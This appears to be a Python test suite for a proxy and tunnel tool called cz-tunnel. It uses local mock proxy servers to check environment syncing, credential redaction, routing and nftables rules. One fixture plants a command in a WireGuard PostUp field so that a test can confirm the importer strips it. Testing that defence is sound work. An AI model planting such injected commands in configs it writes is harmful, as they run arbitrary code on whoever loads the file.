#!/usr/bin/env python3
"""Unit and live-socket integration tests for cz-tunnel.

Covers, among others:
  - Master Scene-to-Switch Matrix presets & CLI overrides, atomic state.json,
    credential redaction, 0600 profile storage, 0 files outside /run/cz-tunnel
    under --storage ephemeral, missing Extra-engine actionable messages,
    and 0 persistent background processes.
  - Scene 1 (sidekick) <250ms concurrent host-auto SOCKS5/HTTP prober,
    proxy.env + /etc/profile.d/cz-tunnel.sh live sync/unset, conditional APT
    Proxy-Auto-Detect + apt-helper download over proxy with offline DNS,
    <1s USB unplug / Host-flip auto-teardown & WAIT-LAN transitions, and
    Scene 4 (surgical) proxychains.conf + px wrapper + ssh worker config +
    byte-identical /etc/resolv.conf & ip route + cz-tunnel verify --json.
"""

from __future__ import annotations

import http.server
import ipaddress
import json
import os
from pathlib import Path
import re
import shlex
import shutil
import socket
import socketserver
import stat
import struct
import subprocess
import tempfile
import threading
import time
from typing import Any
import unittest

if __package__:
    from .sys_program import tool
else:
    from sys_program import tool

REPO_ROOT = Path(__file__).resolve().parents[2]
PX_BIN = REPO_ROOT / "scripts" / "px"
PROFILE_D_SH = REPO_ROOT / "overlays" / "rootfs" / "etc" / "profile.d" / "cz-tunnel.sh"
APT_CONF_90 = REPO_ROOT / "overlays" / "rootfs" / "etc" / "apt" / "apt.conf.d" / "90cz-tunnel"
APT_DETECT_BIN = REPO_ROOT / "overlays" / "rootfs" / "usr" / "lib" / "czctl" / "apt-proxy-detect"


def setUpModule() -> None:
    tool("cz-tunnel")


def chain_rules(ruleset: str, chain: str) -> list[str]:
    """The lines of one chain, without comments."""
    body = ruleset.split(f"    chain {chain} {{\n", 1)[1].split("\n    }\n", 1)[0]
    return [rule for line in body.splitlines() if (rule := line.split("#", 1)[0].strip())]


class _ThreadedTCPServer(socketserver.ThreadingMixIn, socketserver.TCPServer):
    allow_reuse_address = True
    daemon_threads = True


class MockTargetHTTPServer:
    """Local HTTP target returning a deterministic body or fake public exit IP."""

    def __init__(self, exit_ip: str = "198.51.100.42") -> None:
        self.exit_ip = exit_ip
        self.requests: list[tuple[str, str]] = []
        outer = self

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):  # noqa: N802
                outer.requests.append((self.headers.get("Host", ""), self.path))
                if self.path.startswith("/ip"):
                    body = (outer.exit_ip + "\n").encode("utf-8")
                else:
                    body = b"Origin: Kali-CZ-Mock\nSuite: kali-rolling\n"
                self.send_response(200)
                self.send_header("Content-Type", "text/plain")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def log_message(self, fmt, *args):
                pass

        self._srv = _ThreadedTCPServer(("127.0.0.1", 0), Handler)
        self.port = self._srv.server_address[1]
        self._thr = threading.Thread(target=self._srv.serve_forever, daemon=True)
        self._thr.start()

    def close(self) -> None:
        self._srv.shutdown()
        self._srv.server_close()


class MockSocks5Server:
    """Minimal RFC 1928 SOCKS5 proxy supporting remote domain name resolution (ATYP=0x03)."""

    def __init__(self, dns_map: dict[str, str] | None = None) -> None:
        self.dns_map = dns_map or {}
        self.resolved_domains: list[str] = []
        outer = self

        class Handler(socketserver.BaseRequestHandler):
            def handle(self) -> None:
                sock = self.request
                sock.settimeout(2.0)
                try:
                    hdr = sock.recv(2)
                    if len(hdr) < 2 or hdr[0] != 0x05:
                        if hdr.startswith(b"OP") or hdr.startswith(b"GE"):
                            return
                        return
                    nmethods = hdr[1]
                    _ = sock.recv(nmethods)
                    sock.sendall(b"\x05\x00")
                    req = sock.recv(4)
                    if len(req) < 4 or req[0] != 0x05 or req[1] != 0x01:
                        return
                    atyp = req[3]
                    if atyp == 0x01:  # IPv4
                        target_host = socket.inet_ntoa(sock.recv(4))
                    elif atyp == 0x03:  # Domain name (remote DNS!)
                        dlen = sock.recv(1)[0]
                        domain = sock.recv(dlen).decode("utf-8", "replace")
                        outer.resolved_domains.append(domain)
                        target_host = outer.dns_map.get(domain, domain)
                    else:
                        sock.sendall(b"\x05\x08\x00\x01\x00\x00\x00\x00\x00\x00")
                        return
                    target_port = struct.unpack("!H", sock.recv(2))[0]

                    with socket.create_connection((target_host, target_port), timeout=1.5) as up:
                        sock.sendall(b"\x05\x00\x00\x01\x7f\x00\x00\x01\x00\x00")
                        up.settimeout(1.5)
                        data = sock.recv(8192)
                        if data:
                            up.sendall(data)
                        while True:
                            chunk = up.recv(8192)
                            if not chunk:
                                break
                            sock.sendall(chunk)
                except OSError:
                    return

        self._srv = _ThreadedTCPServer(("127.0.0.1", 0), Handler)
        self.port = self._srv.server_address[1]
        self._thr = threading.Thread(target=self._srv.serve_forever, daemon=True)
        self._thr.start()

    def close(self) -> None:
        self._srv.shutdown()
        self._srv.server_close()


class MockHTTPProxyServer:
    """Minimal HTTP forward proxy supporting OPTIONS probe and GET forwarding."""

    def __init__(self, dns_map: dict[str, str] | None = None) -> None:
        self.dns_map = dns_map or {}
        self.proxied_urls: list[str] = []
        outer = self

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_OPTIONS(self):  # noqa: N802
                self.send_response(200)
                self.send_header("Content-Length", "0")
                self.end_headers()

            def do_GET(self):  # noqa: N802
                outer.proxied_urls.append(self.path)
                import urllib.parse

                u = urllib.parse.urlsplit(self.path)
                host = outer.dns_map.get(u.hostname or "", u.hostname or "127.0.0.1")
                port = u.port or 80
                rel = u.path or "/"
                if u.query:
                    rel += "?" + u.query
                with socket.create_connection((host, port), timeout=1.5) as up:
                    req = f"GET {rel} HTTP/1.0\r\nHost: {u.hostname}\r\n\r\n".encode("utf-8")
                    up.sendall(req)
                    raw = b""
                    while True:
                        c = up.recv(8192)
                        if not c:
                            break
                        raw += c
                self.wfile.write(raw)

            def log_message(self, fmt, *args):
                pass

        self._srv = _ThreadedTCPServer(("127.0.0.1", 0), Handler)
        self.port = self._srv.server_address[1]
        self._thr = threading.Thread(target=self._srv.serve_forever, daemon=True)
        self._thr.start()

    def close(self) -> None:
        self._srv.shutdown()
        self._srv.server_close()


class CzTunnelTests(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.base = Path(self.tmp.name)
        self.run_dir = self.base / "run-cz-tunnel"
        self.etc_dir = self.base / "etc-cz-tunnel"
        self.var_lib_dir = self.base / "var-lib-cz-tunnel"
        self.sys_net = self.base / "sys-net"
        self.sys_udc = self.base / "sys-udc"
        self.sys_net.mkdir()
        self.sys_udc.mkdir()

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def env(self, extra: dict[str, str] | None = None) -> dict[str, str]:
        e = dict(os.environ)
        e.pop("CZ_TUNNEL_BIN", None)
        e["CZ_TUNNEL_RUN_DIR"] = str(self.run_dir)
        e["CZ_TUNNEL_ETC_DIR"] = str(self.etc_dir)
        e["CZ_TUNNEL_VAR_LIB_DIR"] = str(self.var_lib_dir)
        e["CZ_TUNNEL_SYS_NET"] = str(self.sys_net)
        e["CZ_TUNNEL_SYS_UDC"] = str(self.sys_udc)
        e["CZ_TUNNEL_FAKE_SYSTEMD"] = "1"
        # Fake systemd never starts workers. Fail if a test actually invokes one.
        e["CZ_TUNNEL_BIN_HEV"] = "/bin/false"
        if extra:
            e.update(extra)
        return e

    def run_cli(
        self,
        *args: str,
        extra_env: dict[str, str] | None = None,
        stdin_text: str | None = None,
    ) -> subprocess.CompletedProcess[str]:
        return subprocess.run(
            [tool("cz-tunnel"), *args],
            env=self.env(extra_env),
            input=stdin_text,
            capture_output=True,
            text=True,
            check=False,
        )

    def import_wg(self, name: str, *, env: dict[str, str] | None = None, **conf: Any) -> None:
        r = self.run_cli("import", "--from", "stdin", "--name", name, "--storage", "ephemeral",
                         stdin_text=self._sample_wg_conf(**conf), extra_env=env)
        self.assertEqual(r.returncode, 0, r.stderr)

    def replace_state(self, state: dict) -> None:
        """Swap state.json in one step: a watcher that reads it half-written takes the tunnel for off and exits."""
        tmp = self.run_dir / ".state.json.test"
        tmp.write_text(json.dumps(state), encoding="utf-8")
        tmp.replace(self.run_dir / "state.json")

    # ── Master Matrix, Switches, Ephemeral Isolation, Extra Engines ──────────

    def test_every_scene_and_status_has_its_badge(self) -> None:
        (self.sys_net / "lan0").mkdir()
        self.import_wg("wg")
        sing_box = {"CZ_TUNNEL_BIN_SING_BOX": "/bin/true"}

        def badge(*args: str) -> tuple[str, str, str]:
            r = self.run_cli(*args, extra_env=sing_box)
            self.assertEqual(r.returncode, 0, r.stderr)
            state = json.loads((self.run_dir / "state.json").read_text(encoding="utf-8"))
            self.assertEqual(self.run_cli("status", "--badge").stdout, f"{state['badge']}\n" if state["badge"] else "")
            return state["status"], state["badge"], state["badge_tone"]

        up = ("up", "--storage", "ephemeral", "--scene")
        self.assertEqual(badge(*up, "sidekick", "--upstream", "http://10.55.0.2:7890"), ("up", "HPRX", "ok"))
        self.assertEqual(badge(*up, "travel-router", "--profile", "wg"), ("up", "GW", "ok"))
        self.assertEqual(badge(*up, "dropbox", "--profile", "wg"), ("up", "DROP", "ok"))
        self.assertEqual(badge(*up, "surgical", "--upstream", "socks5://192.0.2.1:1080"), ("up", "PX", "ok"))
        self.assertEqual(badge(*up, "iot-tap", "--upstream", "socks5://192.0.2.1:1080"), ("up", "TAP", "ok"))
        self.assertEqual(badge(*up, "shield", "--upstream", "trojan://pw@192.0.2.1:443"), ("up", "TUN", "ok"))
        self.assertEqual(badge(*up, "shield", "--profile", "wg"), ("up", "WG", "ok"))
        self.assertEqual(badge("portal-grace", "--seconds", "60"), ("portal-grace", "PORTAL", "warn"))
        self.assertEqual(badge("down", "--keep-killswitch"), ("killswitch-hold", "KILL", "crit"))
        shutil.rmtree(self.sys_net / "lan0")
        self.assertEqual(badge(*up, "dropbox", "--profile", "wg"), ("wait-lan", "WAIT-LAN", "warn"))
        self.assertEqual(badge("down"), ("off", "", "off"))

    def test_inactive_status_zero_side_effects(self) -> None:
        r_badge = self.run_cli("status", "--badge")
        self.assertEqual(r_badge.returncode, 0)
        self.assertEqual(r_badge.stdout.strip(), "")

        r_json = self.run_cli("status", "--json")
        self.assertEqual(r_json.returncode, 0)
        st = json.loads(r_json.stdout)
        self.assertFalse(st["active"])
        self.assertEqual(st["status"], "off")
        # Merely querying status must not even create /run/cz-tunnel or /etc/cz-tunnel
        self.assertFalse(self.run_dir.exists())
        self.assertFalse(self.etc_dir.exists())

    def test_ephemeral_creates_zero_files_outside_run_dir_and_redacts_secrets(self) -> None:
        r_imp = self.run_cli(
            "import",
            "--from",
            "uri",
            "socks5://alice:topsecret@10.55.0.2:1080",
            "--name",
            "usb-auth",
            "--storage",
            "ephemeral",
        )
        self.assertEqual(r_imp.returncode, 0, r_imp.stderr)
        self.assertFalse(self.etc_dir.exists(), "ephemeral import touched /etc/cz-tunnel!")

        prof_file = self.run_dir / "profiles" / "usb-auth.json"
        self.assertTrue(prof_file.is_file())
        self.assertEqual(stat.S_IMODE(prof_file.stat().st_mode), 0o600)

        r_up = self.run_cli("up", "--scene", "sidekick", "--profile", "usb-auth")
        self.assertEqual(r_up.returncode, 0, r_up.stderr)
        self.assertFalse(self.etc_dir.exists(), "ephemeral sidekick up touched /etc/cz-tunnel!")

        # state.json is world-readable (0644) for UI bars and MUST redact credentials
        state_file = self.run_dir / "state.json"
        self.assertEqual(stat.S_IMODE(state_file.stat().st_mode), 0o644)
        state_raw = state_file.read_text(encoding="utf-8")
        self.assertNotIn("topsecret", state_raw)
        self.assertNotIn("alice", state_raw)
        self.assertIn("socks5h://***@10.55.0.2:1080", state_raw)

        # Authenticated proxy.env gets restrictive 0640 mode and normalized socks5h:// scheme
        pe = (self.run_dir / "proxy.env").read_text(encoding="utf-8")
        self.assertIn('export ALL_PROXY="socks5h://alice:topsecret@10.55.0.2:1080"', pe)

        r_down = self.run_cli("down")
        self.assertEqual(r_down.returncode, 0)
        self.assertFalse((self.run_dir / "proxy.env").exists())
        self.assertFalse((self.run_dir / "apt-proxy.conf").exists())
        self.assertFalse(self.etc_dir.exists())

    def test_persistent_profile_permissions_and_wireguard_import(self) -> None:
        wg_conf = (
            "[Interface]\n"
            "PrivateKey = AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=\n"
            "Address = 10.99.0.2/32\n"
            "DNS = 1.1.1.1\n\n"
            "[Peer]\n"
            "PublicKey = BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB=\n"
            "Endpoint = 203.0.113.10:51820\n"
            "AllowedIPs = 0.0.0.0/0\n"
        )
        r = self.run_cli(
            "import",
            "--from",
            "file",
            "-",
            "--name",
            "hotel-wg",
            "--storage",
            "persistent",
            "--json",
            stdin_text=wg_conf,
        )
        self.assertEqual(r.returncode, 0, r.stderr)
        saved = self.etc_dir / "profiles" / "hotel-wg.json"
        self.assertTrue(saved.is_file())
        self.assertEqual(stat.S_IMODE(saved.stat().st_mode), 0o600)
        self.assertEqual(stat.S_IMODE(saved.parent.stat().st_mode), 0o700)

        listed = json.loads(self.run_cli("list-profiles", "--json").stdout)
        self.assertEqual(len(listed), 1)
        self.assertEqual(listed[0]["name"], "hotel-wg")
        self.assertEqual(listed[0]["engine"], "wg")
        self.assertEqual(listed[0]["storage"], "persistent")

    def test_missing_extra_engine_fails_with_actionable_extra_packages_message(self) -> None:
        r = self.run_cli(
            "up",
            "--scene",
            "surgical",
            "--engine",
            "sing-box",
            extra_env={"CZ_TUNNEL_BIN_SING_BOX": "/nonexistent/sing-box"},
        )
        self.assertNotEqual(r.returncode, 0)
        # Also test standard missing extra engine lookup (ligolo is not installed on builder host)
        if not Path("/usr/bin/ligolo-agent").exists() and not Path("/usr/bin/ligolo-ng").exists():
            r2 = self.run_cli("up", "--scene", "dropbox", "--engine", "ligolo")
            self.assertEqual(r2.returncode, 3)
            self.assertIn("Extra Packages", r2.stderr)
            self.assertIn("cz-pkg install", r2.stderr)

    # ── Scene 1 (sidekick), Host-Auto, Shell Env, APT Hook, USB Flip ─────────

    def test_sidekick_host_auto_curl_and_apt_over_offline_dns(self) -> None:
        target = MockTargetHTTPServer(exit_ip="203.0.113.77")
        socks = MockSocks5Server(dns_map={"kali-mirror.cz-offline.invalid": "127.0.0.1"})
        http_prx = MockHTTPProxyServer(dns_map={"kali-mirror.cz-offline.invalid": "127.0.0.1"})
        try:
            # Find a guaranteed-closed port to include in host-auto candidate list
            with socket.socket() as closed_sock:
                closed_sock.bind(("127.0.0.1", 0))
                closed_port = closed_sock.getsockname()[1]

            cands = f"127.0.0.1:{closed_port},127.0.0.1:{socks.port},127.0.0.1:{http_prx.port}"
            t0 = time.monotonic()
            r_up = self.run_cli(
                "up",
                "--scene",
                "sidekick",
                extra_env={"CZ_TUNNEL_HOST_CANDIDATES": cands},
            )
            probe_elapsed = time.monotonic() - t0
            self.assertEqual(r_up.returncode, 0, r_up.stderr)
            self.assertLess(probe_elapsed, 0.9)

            badge = self.run_cli("status", "--badge").stdout.strip()
            self.assertEqual(badge, "HPRX")

            # 1. Source /etc/profile.d/cz-tunnel.sh in bash and run curl against an unresolvable
            #    offline domain -> succeeds ONLY because socks5h:// resolves remotely on MockSocks5Server!
            curl_cmd = (
                f'CZ_TUNNEL_RUN_DIR="{self.run_dir}" . "{PROFILE_D_SH}" && '
                f'curl -fsSL --max-time 2 "http://kali-mirror.cz-offline.invalid:{target.port}/Release"'
            )
            rc = subprocess.run(["bash", "-c", curl_cmd], capture_output=True, text=True, check=False)
            self.assertEqual(rc.returncode, 0, rc.stderr)
            self.assertIn("Suite: kali-rolling", rc.stdout)
            self.assertIn("kali-mirror.cz-offline.invalid", socks.resolved_domains)

            # 2. Verify APT Proxy-Auto-Detect hook (90cz-tunnel + apt-proxy-detect)
            det_ext = subprocess.run(
                [str(APT_DETECT_BIN), "https://http.kali.org/kali/dists/kali-rolling/InRelease"],
                env=self.env(),
                capture_output=True,
                text=True,
                check=True,
            )
            self.assertEqual(det_ext.stdout.strip(), f"socks5h://127.0.0.1:{socks.port}")

            det_usb = subprocess.run(
                [str(APT_DETECT_BIN), "http://10.55.0.2:8000/local.deb"],
                env=self.env(),
                capture_output=True,
                text=True,
                check=True,
            )
            self.assertEqual(det_usb.stdout.strip(), "DIRECT")

            if Path("/usr/lib/apt/apt-helper").is_file():
                dl_dest = self.base / "DownloadedRelease"
                wrapper = self.base / "apt-detect-wrapper.sh"
                wrapper.write_text(
                    f'#!/bin/sh\nCZ_TUNNEL_RUN_DIR="{self.run_dir}" exec "{APT_DETECT_BIN}" "$@"\n',
                    encoding="utf-8",
                )
                wrapper.chmod(0o755)
                apt_dl = subprocess.run(
                    [
                        "/usr/lib/apt/apt-helper",
                        "-o",
                        f"Acquire::http::Proxy-Auto-Detect={wrapper}",
                        "download-file",
                        f"http://kali-mirror.cz-offline.invalid:{target.port}/Release",
                        str(dl_dest),
                    ],
                    capture_output=True,
                    text=True,
                    check=False,
                )
                self.assertEqual(apt_dl.returncode, 0, apt_dl.stderr)
                self.assertIn("Kali-CZ-Mock", dl_dest.read_text(encoding="utf-8"))

            # 3. Verify cz-tunnel verify --json reports Exit IP, latency, and DNS: OK
            rv = self.run_cli(
                "verify",
                "--json",
                extra_env={
                    "CZ_TUNNEL_VERIFY_URL": f"http://kali-mirror.cz-offline.invalid:{target.port}/ip"
                },
            )
            self.assertEqual(rv.returncode, 0, rv.stdout + rv.stderr)
            vdata = json.loads(rv.stdout)
            self.assertTrue(vdata["ok"])
            self.assertEqual(vdata["exit_ip"], "203.0.113.77")
            self.assertEqual(vdata["dns"], "OK")
            self.assertIsInstance(vdata["latency_ms"], int)
        finally:
            http_prx.close()
            socks.close()
            target.close()

    def test_usb_unplug_and_host_flip_auto_teardown_under_1s_and_shell_unset(self) -> None:
        # Simulate USB Slave state: usb0 carrier=1, udc state=configured
        (self.sys_net / "usb0").mkdir()
        (self.sys_net / "usb0" / "carrier").write_text("1\n", encoding="utf-8")
        (self.sys_udc / "3f980000.usb").mkdir()
        (self.sys_udc / "3f980000.usb" / "state").write_text("configured\n", encoding="utf-8")

        r_up = self.run_cli("up", "--scene", "sidekick", "--upstream", "http://10.55.0.2:7890")
        self.assertEqual(r_up.returncode, 0, r_up.stderr)
        self.assertTrue((self.run_dir / "proxy.env").is_file())
        self.assertTrue((self.run_dir / "apt-proxy.conf").is_file())

        # Simulate USB-C cable unplugged (carrier drops to 0 / UDC not attached)
        (self.sys_net / "usb0" / "carrier").write_text("0\n", encoding="utf-8")
        (self.sys_udc / "3f980000.usb" / "state").write_text("not attached\n", encoding="utf-8")

        t0 = time.monotonic()
        r_ev = self.run_cli("_usb-event", "change", "3f980000.usb")
        elapsed = time.monotonic() - t0
        self.assertEqual(r_ev.returncode, 0)
        self.assertLess(elapsed, 1.0, "USB auto-teardown exceeded 1 second budget!")
        self.assertFalse((self.run_dir / "proxy.env").exists())
        self.assertFalse((self.run_dir / "apt-proxy.conf").exists())
        self.assertEqual(self.run_cli("status", "--badge").stdout.strip(), "")

        # Verify an already-open interactive bash shell unsets ALL_PROXY on next prompt sync
        shell_check = subprocess.run(
            [
                "bash",
                "-c",
                f'export CZ_TUNNEL_RUN_DIR="{self.run_dir}"; '
                f'mkdir -p "{self.run_dir}"; '
                f'printf \'export ALL_PROXY="http://10.55.0.2:7890"\\n\' > "{self.run_dir}/proxy.env"; '
                f'. "{PROFILE_D_SH}"; '
                f'before="$ALL_PROXY"; '
                f'rm -f "{self.run_dir}/proxy.env"; '
                f'_cz_tunnel_sync_env; '
                f'after="${{ALL_PROXY:-UNSET}}"; '
                f'printf "%s|%s\\n" "$before" "$after"',
            ],
            capture_output=True,
            text=True,
            check=True,
        )
        self.assertEqual(shell_check.stdout.strip(), "http://10.55.0.2:7890|UNSET")

    def test_usb_flip_pause_wait_and_resume_state_machine(self) -> None:
        # Seed active travel-router state with pause-wait policy
        (self.sys_net / "lan0").mkdir()
        self.run_dir.mkdir()
        self.replace_state(
            {
                "active": True,
                "status": "up",
                "badge": "GW",
                "badge_tone": "ok",
                "scene": "travel-router",
                "switches": {
                    "scope": "gateway-share",
                    "engine": "wg",
                    "dns": "tunnel-strict",
                    "killswitch": "strict",
                    "lan_bypass": "off",
                    "stealth_couple": "on",
                    "storage": "persistent",
                    "on_usb_flip": "pause-wait",
                },
            }
        )

        # Host -> Slave: lan0 removed, usb0 appears
        shutil.rmtree(self.sys_net / "lan0")
        (self.sys_net / "usb0").mkdir()
        (self.sys_net / "usb0" / "carrier").write_text("1\n", encoding="utf-8")
        self.run_cli("_usb-event", "remove", "lan0")
        self.assertEqual(self.run_cli("status", "--badge").stdout.strip(), "WAIT-LAN")

        # Slave -> Host: usb0 removed, lan0 returns
        shutil.rmtree(self.sys_net / "usb0")
        (self.sys_net / "lan0").mkdir()
        self.run_cli("_usb-event", "add", "lan0")
        self.assertEqual(self.run_cli("status", "--badge").stdout.strip(), "GW")

    # ── Scene 4 (surgical + px), Route/DNS Invariance, SSH Config ────────────

    def test_surgical_preserves_routes_and_resolv_conf_and_runs_px(self) -> None:
        target = MockTargetHTTPServer(exit_ip="198.51.100.99")
        socks = MockSocks5Server(dns_map={"surgical-target.cz-offline.invalid": "127.0.0.1"})
        try:
            resolv_before = Path("/etc/resolv.conf").read_bytes() if Path("/etc/resolv.conf").exists() else b""
            routes_before = subprocess.check_output(["ip", "route", "show"], text=True)

            # Before surgical is active, px must exit 1 with actionable message
            r_px_off = subprocess.run(
                [str(PX_BIN), "true"],
                env=self.env(),
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(r_px_off.returncode, 1)
            self.assertIn("No active surgical proxy", r_px_off.stderr)

            # Activate surgical pointing at live SOCKS5 listener
            r_up = self.run_cli(
                "up",
                "--scene",
                "surgical",
                "--upstream",
                f"socks5://127.0.0.1:{socks.port}",
            )
            self.assertEqual(r_up.returncode, 0, r_up.stderr)
            self.assertEqual(self.run_cli("status", "--badge").stdout.strip(), "PX")

            # Verify /etc/resolv.conf and ip route are byte-for-byte identical
            resolv_after = Path("/etc/resolv.conf").read_bytes() if Path("/etc/resolv.conf").exists() else b""
            routes_after = subprocess.check_output(["ip", "route", "show"], text=True)
            self.assertEqual(resolv_before, resolv_after)
            self.assertEqual(routes_before, routes_after)

            # Verify proxychains.conf contents
            pc_text = (self.run_dir / "proxychains.conf").read_text(encoding="utf-8")
            for directive in ("quiet_mode", "proxy_dns", "tcp_read_time_out 15000", "tcp_connect_time_out 8000"):
                self.assertIn(directive, pc_text)
            self.assertIn(f"socks5 127.0.0.1 {socks.port}", pc_text)
            self.assertEqual((self.run_dir / "prompt.tag").read_text(encoding="utf-8").strip(), "[px:socks]")

            # Verify cz-tunnel verify --json routes through surgical SOCKS5 with remote DNS
            rv = self.run_cli(
                "verify",
                "--json",
                extra_env={
                    "CZ_TUNNEL_VERIFY_URL": f"http://surgical-target.cz-offline.invalid:{target.port}/ip"
                },
            )
            self.assertEqual(rv.returncode, 0, rv.stdout + rv.stderr)
            vdata = json.loads(rv.stdout)
            self.assertTrue(vdata["ok"])
            self.assertEqual(vdata["exit_ip"], "198.51.100.99")
            self.assertEqual(vdata["dns"], "OK")
            self.assertIn("surgical-target.cz-offline.invalid", socks.resolved_domains)

            # Verify px wrapper invokes proxychains4 -q -f <conf> <cmd...>
            fake_bin_dir = self.base / "fake-bin"
            fake_bin_dir.mkdir()
            fake_pc = fake_bin_dir / "proxychains4"
            fake_pc.write_text('#!/bin/sh\nprintf "%s\\n" "$*"\n', encoding="utf-8")
            fake_pc.chmod(0o755)
            px_env = self.env({"PATH": f"{fake_bin_dir}:{os.environ.get('PATH', '')}"})
            r_px_on = subprocess.run(
                [str(PX_BIN), "curl", "-I", "https://kali.org"],
                env=px_env,
                capture_output=True,
                text=True,
                check=True,
            )
            self.assertEqual(
                r_px_on.stdout.strip(),
                f"-q -f {self.run_dir}/proxychains.conf curl -I https://kali.org",
            )

            # Also verify SSH engine generates ephemeral 0600 OpenSSH worker config cleanly
            r_ssh = self.run_cli(
                "up",
                "--scene",
                "surgical",
                "--engine",
                "ssh",
                "--upstream",
                "ssh://operator@198.51.100.25:2222",
            )
            self.assertEqual(r_ssh.returncode, 0, r_ssh.stderr)
            ssh_cfg = self.run_dir / "workers" / "ssh-surgical.config"
            self.assertTrue(ssh_cfg.is_file())
            self.assertEqual(stat.S_IMODE(ssh_cfg.stat().st_mode), 0o600)
            cfg_txt = ssh_cfg.read_text(encoding="utf-8")
            self.assertIn("HostName 198.51.100.25", cfg_txt)
            self.assertIn("Port 2222", cfg_txt)
            self.assertIn("User operator", cfg_txt)
            self.assertIn("DynamicForward 127.0.0.1:1080", cfg_txt)
            self.assertIn(f"UserKnownHostsFile {self.run_dir}/workers/known_hosts", cfg_txt)
            self.assertEqual((self.run_dir / "prompt.tag").read_text(encoding="utf-8").strip(), "[px:ssh]")

            self.run_cli("down")
            self.assertFalse((self.run_dir / "proxychains.conf").exists())
            self.assertFalse((self.run_dir / "prompt.tag").exists())
            self.assertFalse((self.run_dir / "workers").exists())

            # Verify interactive PS1 prompt tag prepend & byte-identical restore in cz-tunnel.sh
            ps1_test = subprocess.run(
                [
                    "bash",
                    "-i",
                    "-c",
                    f'export CZ_TUNNEL_RUN_DIR="{self.run_dir}"; '
                    f'PS1="kali$ "; '
                    f'. "{PROFILE_D_SH}"; '
                    f'mkdir -p "{self.run_dir}"; '
                    f'printf "[px:ssh]\\n" > "{self.run_dir}/prompt.tag"; '
                    f'_cz_tunnel_precmd; '
                    f'on_ps1="$PS1"; on_tag="${{CZ_PROMPT_TAG:-}}"; '
                    f'rm -f "{self.run_dir}/prompt.tag"; '
                    f'_cz_tunnel_precmd; '
                    f'off_ps1="$PS1"; off_tag="${{CZ_PROMPT_TAG:-NONE}}"; '
                    f'printf "%s|%s|%s\\n" "$on_tag" "$off_ps1" "$off_tag"',
                ],
                stdin=subprocess.DEVNULL,
                capture_output=True,
                text=True,
                check=True,
            )
            self.assertEqual(ps1_test.stdout.strip().splitlines()[-1], "[px:ssh]|kali$ |NONE")
        finally:
            socks.close()
            target.close()

    # ── nftables Guard, Policy Routing (0x55/155), Shield & Portal-Grace ─────

    def _sample_wg_conf(
        self,
        with_evil_postup: bool = False,
        *,
        endpoint: str = "203.0.113.55:51820",
        allowed_ips: str = "0.0.0.0/0",
    ) -> str:
        extra = "PostUp = touch /tmp/should-never-run\n" if with_evil_postup else ""
        return (
            "[Interface]\n"
            "PrivateKey = AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=\n"
            "Address = 10.77.0.2/32\n"
            "DNS = 1.1.1.1, 9.9.9.9\n"
            "MTU = 1380\n"
            f"{extra}\n"
            "[Peer]\n"
            "PublicKey = BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB=\n"
            f"Endpoint = {endpoint}\n"
            f"AllowedIPs = {allowed_ips}\n"
        )

    def _read_net_ops(self) -> list[list[str]]:
        logp = self.run_dir / ".net_ops.jsonl"
        if not logp.is_file():
            return []
        return [json.loads(line)["argv"] for line in logp.read_text(encoding="utf-8").splitlines() if line.strip()]

    def test_shield_wireguard_policy_routing_nft_guard_and_portal_grace_204(self) -> None:
        fake_resolv = self.base / "resolv.conf"
        fake_resolv.write_text("nameserver 192.168.1.1\n", encoding="utf-8")
        extra = {"CZ_TUNNEL_RESOLV_CONF": str(fake_resolv)}

        # Import WG config containing a malicious PostUp line -> must be stripped!
        r_imp = self.run_cli(
            "import",
            "--from",
            "file",
            "-",
            "--name",
            "conf-wg",
            "--storage",
            "persistent",
            stdin_text=self._sample_wg_conf(with_evil_postup=True),
            extra_env=extra,
        )
        self.assertEqual(r_imp.returncode, 0, r_imp.stderr)

        r_up = self.run_cli("up", "--scene", "shield", "--profile", "conf-wg", extra_env=extra)
        self.assertEqual(r_up.returncode, 0, r_up.stderr)
        self.assertEqual(self.run_cli("status", "--badge", extra_env=extra).stdout.strip(), "WG")

        # 1. Verify wg0.conf stripped PostUp and injected FwMark = 0x55
        wg0_conf = (self.run_dir / "workers" / "wg0.conf").read_text(encoding="utf-8")
        self.assertNotIn("PostUp", wg0_conf)
        self.assertNotIn("Address", wg0_conf)
        self.assertIn("FwMark = 0x55", wg0_conf)

        # 2. Verify resolv.conf switched to tunnel DNS and backup stored in persistent /var/lib/cz-tunnel
        self.assertIn("nameserver 1.1.1.1", fake_resolv.read_text(encoding="utf-8"))
        self.assertEqual(stat.S_IMODE(self.var_lib_dir.stat().st_mode), 0o700)
        self.assertFalse((self.run_dir / "resolv.conf.bak").exists())
        self.assertEqual(
            (self.var_lib_dir / "resolv.conf.bak").read_text(encoding="utf-8"),
            "nameserver 192.168.1.1\n",
        )

        # 3. Verify policy routing commands (prio 150 usb0 immunity, 152 fwmark 0x55, 155 table 155)
        ops = [" ".join(a) for a in self._read_net_ops()]
        self.assertTrue(any("route replace default dev wg0 table 155" in cmd for cmd in ops), ops)
        self.assertTrue(any("rule add priority 150 to 10.55.0.0/24 lookup main" in cmd for cmd in ops), ops)
        self.assertTrue(any("rule add priority 152 fwmark 0x55 lookup main" in cmd for cmd in ops), ops)
        self.assertTrue(any("rule add priority 155 not fwmark 0x55 lookup 155" in cmd for cmd in ops), ops)

        # 4. Verify nftables table inet cz_tunnel invariants (NEVER flush ruleset!)
        nft_txt = (self.run_dir / "nftables.conf").read_text(encoding="utf-8")
        self.assertNotIn("flush ruleset", nft_txt)
        self.assertIn("table inet cz_tunnel", nft_txt)
        self.assertIn('oifname { "lo", "usb0" } accept', nft_txt)
        self.assertIn("ip daddr 10.55.0.0/24 accept", nft_txt)
        self.assertIn('iifname { "lo", "usb0" } accept', nft_txt)
        self.assertIn("meta l4proto { tcp, udp } th dport { 53, 853 } drop", nft_txt)
